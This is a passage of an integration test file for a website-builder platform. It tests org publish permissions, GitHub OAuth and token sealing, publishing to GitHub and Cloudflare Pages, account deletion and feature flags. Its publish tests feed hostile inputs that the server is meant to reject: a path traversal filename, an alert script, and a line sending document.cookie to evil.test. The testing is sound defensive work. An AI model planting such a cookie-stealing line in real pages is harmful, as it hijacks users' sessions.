      // Alice grants Dave publish permission -> Dave can now configure publish target
      assert.equal((await request(`/api/orgs/${orgId}/members/dave`, { user: 'alice', method: 'PATCH', data: { role: 'editor', canPublish: true, canDeleteSites: false } })).status, 200)
      assert.equal((await request('/api/projects/org-kape/publish-target', { user: 'dave', method: 'PUT', data: { provider: 'cloudflare', project: 'kape-demo' } })).status, 200)
    })
    await t.test('supports GitHub OAuth (beta invite gate + sealed token) and Direct Publishing to GitHub & Cloudflare Pages', async () => {
      // 1. GitHub OAuth login requires a valid beta invite in invite mode
      const uninvitedStart = await request('/api/auth/github/start?purpose=login')
      assert.equal(uninvitedStart.status, 302)
      const uninvUrl = new URL(uninvitedStart.response.headers.get('location'))
      const uninvCookie = uninvitedStart.response.headers.get('set-cookie').split(';')[0]
      const uninvCb = await request(`/api/auth/github/callback?code=ghcode&state=${uninvUrl.searchParams.get('state')}`, { cookie: uninvCookie })
      assert.equal(uninvCb.status, 302)
      assert.ok(uninvCb.response.headers.get('location').includes('error=github'))

      // 2. Alice connects GitHub for publishing (incremental repo + read:org scopes)
      const pubStart = await request('/api/auth/github/start?purpose=publish', { user: 'alice' })
      assert.equal(pubStart.status, 302)
      const pubUrl = new URL(pubStart.response.headers.get('location'))
      assert.ok(pubUrl.searchParams.get('scope').includes('read:org'))
      const pubCookie = pubStart.response.headers.get('set-cookie').split(';')[0]
      const pubCb = await request(`/api/auth/github/callback?code=ghcode&state=${pubUrl.searchParams.get('state')}`, {
        user: 'alice',
        headers: { Cookie: `${people.alice.cookie}; ${pubCookie}` },
      })
      assert.equal(pubCb.status, 302)
      assert.equal(pubCb.response.headers.get('location'), '/dashboard?connected=github')

      // Sealed token is encrypted in D1 and never exposed by /api/connections
      const rawConnRow = await db.prepare('SELECT sealed_token FROM provider_connections WHERE user_id=\'alice\' AND provider=\'github\'').first()
      assert.ok(rawConnRow?.sealed_token && !rawConnRow.sealed_token.includes('gho_mock_secret_token'))
      const conns = await request('/api/connections', { user: 'alice' })
      assert.equal(conns.value.github.connected, true)
      assert.ok(!JSON.stringify(conns.value).includes('gho_mock_secret_token'))

      // 3. List GitHub Orgs & repos, configure GitHub Org target, and publish atomically
      const ghTargets = await request('/api/publishing/github/targets', { user: 'alice' })
      assert.equal(ghTargets.status, 200)
      assert.ok(ghTargets.value.organizations.includes('GetLikha'))

      assert.equal((await request('/api/projects/org-kape/publish-target', {
        user: 'alice',
        method: 'PUT',
        data: { provider: 'github', owner: 'GetLikha', repo: 'kape-site', branch: 'main' },
      })).status, 200)

      // Path traversal, arbitrary JS, malicious likha-motion.js, invalid base64, bad branch refs, and private custom domains are rejected
      assert.equal((await request('/api/projects/org-kape/publish', {
        user: 'alice',
        method: 'POST',
        data: { files: { '../escape.html': { content: 'bad', encoding: 'utf-8' }, 'index.html': { content: 'ok', encoding: 'utf-8' } } },
      })).status, 400)
      assert.equal((await request('/api/projects/org-kape/publish', {
        user: 'alice',
        method: 'POST',
        data: { files: { 'evil.js': { content: 'alert(1)', encoding: 'utf-8' }, 'index.html': { content: 'ok', encoding: 'utf-8' } } },
      })).status, 400)
      assert.equal((await request('/api/projects/org-kape/publish', {
        user: 'alice',
        method: 'POST',
        data: { files: { 'assets/likha-motion.js': { content: 'fetch("https://evil.test/?c="+document.cookie)', encoding: 'utf-8' }, 'index.html': { content: 'ok', encoding: 'utf-8' } } },
      })).status, 400)
      assert.equal((await request('/api/projects/org-kape/publish', {
        user: 'alice',
        method: 'POST',
        data: { files: { 'assets/pic.png': { content: '%%%not-base64%%%', encoding: 'base64' }, 'index.html': { content: 'ok', encoding: 'utf-8' } } },
      })).status, 400)
      assert.equal((await request('/api/projects/org-kape/publish-target', {
        user: 'alice',
        method: 'PUT',
        data: { provider: 'github', owner: 'GetLikha', repo: 'kape-site', branch: '-evil' },
      })).status, 400)
      assert.equal((await request('/api/projects/org-kape/publish-target', {
        user: 'alice',
        method: 'PUT',
        data: { provider: 'github', owner: 'GetLikha', repo: 'kape-site', branch: 'main', customDomain: '127.0.0.1' },
      })).status, 400)

      const ghPub = await request('/api/projects/org-kape/publish', {
        user: 'alice',
        method: 'POST',
        data: { files: { 'index.html': { content: '<!doctype html><h1>Kape</h1>', encoding: 'utf-8' }, '_headers': { content: '/*\n  X-Content-Type-Options: nosniff\n', encoding: 'utf-8' } } },
      })
      assert.equal(ghPub.status, 201)
      assert.equal(ghPub.value.deployment.status, 'live')
      assert.equal(ghPub.value.deployment.commitSha, 'abcdef1234567890abcdef1234567890abcdef12')

      // 4. Connect Cloudflare Pages & Direct Upload publish
      assert.equal((await request('/api/connections/cloudflare', {
        user: 'alice',
        method: 'POST',
        data: { accountId: '0123456789abcdef0123456789abcdef', apiToken: 'cf_scoped_pages_token_1234567890' },
      })).status, 201)
      assert.equal((await request('/api/projects/org-kape/publish-target', {
        user: 'alice',
        method: 'PUT',
        data: { provider: 'cloudflare', project: 'kape-demo' },
      })).status, 200)
      const cfPub = await request('/api/projects/org-kape/publish', {
        user: 'alice',
        method: 'POST',
        data: { files: { 'index.html': { content: '<!doctype html><h1>Kape CF</h1>', encoding: 'utf-8' } } },
      })
      assert.equal(cfPub.status, 201)
      assert.equal(cfPub.value.deployment.url, 'https://kape-demo.pages.dev')

      // Verify deployment history recorded both GitHub and Cloudflare Pages deployments
      const deps = await request('/api/projects/org-kape/deployments', { user: 'alice' })
      assert.equal(deps.status, 200)
      assert.equal(deps.value.deployments.length, 2)
    })
    await t.test('deletes only the confirmed account and its data, while protecting the administrator', async () => {
      assert.equal((await request('/api/account', { user: 'alice', method: 'DELETE', data: { email: 'wrong@example.com' } })).status, 400)
      assert.equal((await request('/api/account', { user: 'admin', method: 'DELETE', data: { email: 'admin@example.com' } })).status, 403)
      assert.equal((await request('/api/account', { user: 'alice', method: 'DELETE', data: { email: 'alice@example.com' } })).status, 200)
      assert.equal((await request('/api/session', { user: 'alice' })).status, 401)
      assert.equal((await db.prepare('SELECT COUNT(*) n FROM projects WHERE owner_id=\'alice\'').first()).n, 0)
      assert.equal(await db.prepare('SELECT subject FROM identities WHERE user_id=\'alice\'').first(), null)
      assert.equal((await request('/api/admin/overview', { user: 'admin' })).status, 200)
    })
    await t.test('blocks frozen platform routes by default when feature flags are not enabled', async () => {
      const frozenMf = new Miniflare({
        modules: true,
        scriptPath: 'dist/platform/worker.mjs',
        compatibilityDate: '2026-07-01',
        outboundService,
        d1Databases: ['DB'],
        durableObjects: { COLLAB_ROOM: 'CollabRoom' },
        bindings: {
          APP_ORIGIN: origin,
          AUTH_SECRET: secret,
          GITHUB_CLIENT_ID: 'local-gh-client',
          GITHUB_CLIENT_SECRET: randomBytes(32).toString('base64url'),
          REGISTRATION_MODE: 'invite',
        },
      })
      try {
        const frozenDb = await frozenMf.getD1Database('DB')
        for (const file of ['server/vibe/migrations/0001_platform.sql', 'server/vibe/migrations/0002_collaboration.sql', 'server/vibe/migrations/0003_orgs_and_publishing.sql']) {
          for (const statement of (await readFile(file, 'utf8')).split(';').map(s => s.trim()).filter(Boolean)) await frozenDb.prepare(statement).run()
        }
        const tok = randomBytes(32).toString('base64url')
        const csrfTok = mac(`csrf:${tok}`)
        await frozenDb.prepare('INSERT INTO users(id,email,name,role,created_at) VALUES(?,?,?,?,?)').bind('u1', 'u1@example.com', 'User 1', 'user', timestamp).run()
        await frozenDb.prepare('INSERT INTO sessions(token_hash,user_id,expires_at,created_at) VALUES(?,?,?,?)').bind(sha(tok), 'u1', timestamp + 3600, timestamp).run()
        const hdrs = { Cookie: `__Host-vibe-session=${tok}`, 'X-Vibe-Csrf': csrfTok, Origin: origin, 'Content-Type': 'application/json' }

        const cfg = await (await frozenMf.dispatchFetch(`${origin}/api/config`)).json()
        assert.equal(cfg.collaborationEnabled, false)
        assert.equal(cfg.publishingEnabled, false)
        assert.equal(cfg.organizationsEnabled, false)
        assert.equal(cfg.githubEnabled, false)

        assert.equal((await frozenMf.dispatchFetch(`${origin}/api/auth/github/start`)).status, 403)
        assert.equal((await frozenMf.dispatchFetch(`${origin}/api/orgs`, { headers: hdrs })).status, 403)
        assert.equal((await frozenMf.dispatchFetch(`${origin}/api/connections`, { headers: hdrs })).status, 403)
        assert.equal((await frozenMf.dispatchFetch(`${origin}/api/collab/invites/accept`, { method: 'POST', headers: hdrs, body: JSON.stringify({ code: 'abc' }) })).status, 403)
      } finally {
        await frozenMf.dispose()
      }
    })
  })
} finally { await mf.dispose() }
